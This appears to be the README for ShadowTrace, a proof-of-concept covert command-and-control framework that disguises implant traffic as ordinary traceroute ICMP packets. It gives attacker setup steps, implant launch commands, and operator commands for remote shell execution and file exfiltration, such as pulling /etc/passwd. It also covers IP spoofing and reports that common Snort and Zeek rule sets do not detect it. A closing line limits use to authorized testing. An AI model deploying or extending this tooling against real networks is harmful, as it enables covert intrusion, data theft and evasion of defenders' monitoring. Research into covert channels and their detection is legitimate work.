# ShadowTrace — Traceroute Mimicry Covert-Channel C2

**English** | [日本語](README.ja.md)

ShadowTrace is a PoC C2 framework that hides command-and-control traffic inside an
ordinary-looking `traceroute`. The implant walks TTLs like a real traceroute; the server
answers "unreachable" probes with ICMP Time Exceeded packets — and hides data in their
payload. Results travel back in the sequence field of Echo Requests. To an IDS, the whole
session is just a completed traceroute.

- **Server → implant (downstream)**: data hides in the payload of ICMP Time Exceeded
  packets, up to 520 bytes each. Every Time Exceeded must quote the probe that caused it —
  the quote header here is an exact copy of the implant's probe, so it passes deep
  inspection by construction
- **Implant → server (upstream)**: 2 bytes of data ride in the `ICMP.seq` field of each
  Echo Request probe. The IP layer carries nothing (`IP.id` stays a kernel-style counter)
- **No session state**: each probe simply declares *which position* it wants; a lost
  packet is recovered by asking for the same position again. Uploads end with a 16-bit
  md5 checksum — corrupted or injected results are discarded, never executed
- **Idle is not silent**: with nothing queued, every poll cycle is a complete, successful
  traceroute (real routers answer the prefix, the "destination" answers Echo Reply)

## Quick Start

### 1. Requirements

```bash
python3 3.8+        # both endpoints
pip install scapy
sudo                # root (raw sockets) on both endpoints
```

### 2. Pick REAL_HOPS

Run `tracert <C2_IP>` (Windows) / `traceroute <C2_IP>` (Linux) and count the output
lines (real routers + 1). Both ends must use the same value (1..29, validated at startup).

### 3. Start the server (attacker)

```bash
sudo python3 server.py <SERVER_IP> <REAL_HOPS> [--debug] [--spoof-exclude o1,o2]
# e.g.: the path to the server is 2 routers + the server itself
sudo python3 server.py 192.168.1.100 3
```

> **ICMP echo note**: the server automatically disables the OS echo auto-reply
> (`/proc/sys/net/ipv4/icmp_echo_ignore_all=1`, restored on exit). Without this, the
> kernel would double-answer every probe and break the traceroute mimicry. The startup
> banner prints `OS ICMP reply : disabled`. On hardened hosts with a read-only
> `/proc/sys` the setting can fail silently — verify with
> `cat /proc/sys/net/ipv4/icmp_echo_ignore_all` (must be 1), and stop other ping
> services on the host.

Server CLI:

```
C2> whoami                    # any shell command (chunk 0 = "EXEC" header)
C2> dl /etc/passwd copy.txt   # file download (chunk 0 = "SAVE" header, md5-verified)
C2> queue / sessions / stats  # status
C2> clear                     # clear queue
C2> drop all                  # drop lingering sessions (use after tests)
C2> drop 192.168.1.50         # drop one source's session
C2> exit
```

Non-interactive: the CLI reads stdin, so it can be fed from a FIFO:

```bash
mkfifo /tmp/c2in
sleep 100000000 > /tmp/c2in &                 # keep the FIFO open (prevents EOF)
sudo python3 server.py 192.168.1.100 3 < /tmp/c2in
echo 'whoami' > /tmp/c2in                     # queue a command
```

### 4. Start the client (implant)

```bash
sudo python3 client.py <C2_IP> <REAL_HOPS> [POLL_INTERVAL_SEC] [--debug] [--spoof-exclude o1,o2]
# e.g.: poll every 5 s
sudo python3 client.py 192.168.1.100 3 5
```

The client runs forever; **Ctrl+C** to stop. Default logging is quiet (result lines
only); `--debug` restores the full verbose log.

### 5. What you should see

| Action | Expected result | Typical time |
|---|---|---|
| idle (nothing queued) | repeated complete traceroutes; server answers Echo Reply (plain ping) only | ~7 s / cycle |
| `whoami` / `id` | command delivered → executed → result uploaded | ~12 s |
| `dl` 24 KB | 49 packets, file saved on the client, md5 verified | ~33 s |
| `dl` 3 MB | 5,767 packets in one session | ~36 min |

The client prints the executed result and `DL verified <md5>` on successful downloads;
the server prints `Transfer complete (N words, tag 0x….OK)` ("word" = the 2-byte
upstream unit, see *How the wire works*).

### Options

| Option | Meaning |
|---|---|
| `REAL_HOPS` | Destination-inclusive hop count, 1..29; **must match on both ends** |
| `POLL_INTERVAL_SEC` | Client poll period (default 5 s; also the idle traceroute cycle) |
| `--debug` | Full verbose logging (default = quiet) |
| `--spoof-exclude` | 4th octets the spoofed-IP cycle must skip (comma separated; must match on both ends). Keeps the cycle away from real hosts in the /24 |

## How the wire works

Two directions, one addressing scheme. Every probe carries a 14-bit **position** in
`ICMP.id` — the implant asks for a position, the server answers that exact position.
Downstream and upstream have independent position counters.

| Question | Answer |
|---|---|
| How does the implant ask for work? | One poll probe per cycle ("adoption probe", internally the *badge*: `ICMP.id = [REQ \| 0]`, `seq = 0x5354`). If the queue is empty the server replies with a plain ping Echo Reply — identical to idle traffic |
| Where is downstream data? | In the **quote payload** of the Time Exceeded: 64..520 bytes (a full-chunk Time Exceeded is exactly 576 bytes on the wire, the RFC 1812 maximum). The quote header mirrors the implant's probe byte-for-byte |
| Where is upstream data? | In `ICMP.seq` of Echo Request probes: **2 bytes per probe** (the spec calls this a "word"). The final probe ("FIN") carries a 16-bit md5 checksum of the whole upload |
| What do the other probes look like? | Filler/padding probes shaped like normal traceroute probes (padding flag = "PAD" internally); a completed row gets answered like the destination being found (Echo Reply) |
| Which source IPs appear? | The server replies from spoofed router addresses (cyclic numbering inside the server's /24) with a reverse TTL gradient (`64 − hop`) |
| What if packets are lost? | The implant re-asks the same position — the server answers statelessly, so there is nothing to resynchronize. Three consecutive losses abort cleanly; the transfer is re-adopted on the next poll |
| Unknown probes? | Answered with a plain ping Echo Reply — no C2 semantics |

## Troubleshooting

| Symptom | Cause / Fix |
|---|---|
| `[CFG] ERROR` at startup | `REAL_HOPS` missing or out of 1..29, or the two ends disagree — use the same value |
| Double Echo Reply / broken mimicry | The OS is auto-answering pings. The server sets `icmp_echo_ignore_all=1` itself (restored on exit) — check the startup banner line. On read-only `/proc/sys` hosts it can fail silently: verify with `cat /proc/sys/net/ipv4/icmp_echo_ignore_all` (must be 1), and stop other ping services |
| Queued item never delivered | A stale client process is stealing the poll probes; kill leftover `client.py` processes |
| Session stuck mid-transfer | Lingering sessions from a previous run — server CLI: `drop all`, then retry |
| No reply at some hop | The spoofed-IP cycle hit a real host/infrastructure address — restart **both** ends with `--spoof-exclude` listing those 4th octets |
| One lost packet | Normal: the client re-asks the same position and recovers automatically |
| 3 consecutive losses | Clean abort; the transfer is re-adopted at the next poll (nothing to do) |
| `FIN tag mismatch` | Upload was corrupted/injected → result discarded by design; re-run the command |
| Total silence | Server crashed — check its log; verify file md5s (below) and restart. Also: if the server was started **without** the stdin FIFO redirect (`< /tmp/c2in`), the CLI reads a dead TTY and external writes hang forever — restart it per Quick Start step 3 |

## Performance (lab, N=10)

Unit note: a downstream **chunk** is up to 520 B per Time Exceeded packet; an upstream
chunk is 2 B per Echo Request packet (the spec calls it a "word").

| Metric | Value |
|---|---|
| Idle cycle (2 real routers) | ~7 s, complete traceroute |
| Shell command (`id`) round trip | med 12.4 s (poll ~1.5 s / downstream ~0.1 s / upstream ~9.7 s) |
| Downstream: 24 KB file | med 32.5 s end-to-end → **~11.2 kbit/s effective** |
| Downstream scaling | ~10.2–11.2 kbit/s, size-invariant (1 KB → 3 MB) |
| Downstream capacity | ≈ 8.3 MB per session (3 MB demonstrated, md5 match) |
| Upstream: results | **~43 bit/s** (2 B per Echo Request), ≈ 32 KB per session |

Bandwidth is the price of full pacing-compliant mimicry — a pacing-off ceiling measures
~100 kbit/s (≈10× faster) but breaks the traceroute tempo.

## Detection

Scanned with **Snort 3.12.2 (ET + Talos, 56,728 rules) and Zeek 8.0.10** against Windows
`ping`/`tracert` baselines: **no tool-specific signature fires**. Every ShadowTrace pcap
produces exactly the alert set of a real `tracert` (generic Echo Reply rules only), and
the 576-byte quote Time Exceeded matches no rule in the set. Under the same battery,
ptunnel-ng shows a tool-specific fingerprint ("OpenSSH in ICMP payload"); ShadowTrace
and a ping-mimicry channel show none.

## Files

| File | Role | md5 |
|------|------|-----|
| `server.py` | C2 server | `8a54e7cbf45365017e1f37969149b882` |
| `client.py` | Implant | `b472175565babc0fa6bba3b1ce154d1a` |

## Author
[Daiki Ito](https://x.com/olc_felis)  
[Ayato Shitomi](https://x.com/AyatoShitomi)  
Masahiko Takenaka

## Notes

- Tested on Python 3.10 / scapy 2.5+ in a Docker lab (4 hosts, 2 real router hops)
- For educational and authorized security testing only — run it only in networks you
  own or have explicit permission to test.
